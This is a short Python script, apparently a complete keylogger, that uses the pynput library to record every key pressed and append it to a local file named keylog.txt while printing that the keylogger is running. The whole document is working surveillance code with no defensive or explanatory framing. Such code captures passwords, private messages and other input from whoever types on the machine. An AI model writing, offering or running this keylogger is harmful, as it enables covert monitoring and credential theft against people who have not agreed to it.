from pynput.keyboard import Listener

def write_to_file(key):
    key = str(key).replace("'", "")
    with open("keylog.txt", "a") as file:
        file.write(key + "\n")
with Listener(on_press=write_to_file) as listener:
    print("Keylogger is running...")
    listener.join()